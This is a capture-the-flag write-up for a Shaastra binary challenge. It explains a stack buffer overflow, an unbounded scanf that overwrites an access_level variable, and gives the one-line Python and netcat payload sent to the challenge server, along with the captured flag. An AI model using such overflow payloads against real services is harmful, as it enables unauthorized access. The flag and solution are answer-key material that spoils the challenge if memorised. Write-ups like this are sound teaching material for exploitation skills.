# Challenge 11 — ERROR 404!

## Question

We found an internal authentication gate, but every time we try to log in with our username, the server just throws an ERROR 404! and shuts us out. Apparently only an administrator with the right access level can retrieve the secret file.
Download the attached binary (err) to inspect how it works locally, then connect to the live service to get the flag: nc 34.100.195.217 5001
Flag format: Shaastra{...}

## How did I solved it

--- Files found
err (Linux ELF binary)

--- What was wrong

    Disassembling the `vuln` function in `err` showed a classic stack buffer overflow:
    - An input buffer is allocated at `rbp - 0x50` (80 bytes).
    - A 4-byte integer `access_level` is stored right after it at `rbp - 0x4`, initialized to `0`.
    - The program reads the username using `scanf("%s", buffer)` with no length limit.
    - After reading input, it checks if `access_level == 0x539` (1337). If it matches, it reads and prints `flag.txt`; otherwise it prints `Error 404 !`.

    Since `0x50 - 0x4 = 0x4C = 76` bytes, sending 76 bytes of padding followed by `1337` (`0x00000539` in little-endian: `\x39\x05\x00\x00`) overwrites `access_level` with `1337`.

-- How It Was Solved (AI-Assisted Script)

    I asked AI to inspect the binary and send the 76-byte padding + little-endian `0x539` payload to `nc 34.100.195.217 5001`:

    python3 -c 'import sys; sys.stdout.buffer.write(b"A"*76 + b"\x39\x05\x00\x00\n")' | nc 34.100.195.217 5001

chat session link - 

--- Output & Flag

y0u'v3 g0t 1t ! Fl@g: Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}

## Flag

Final flag found - Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
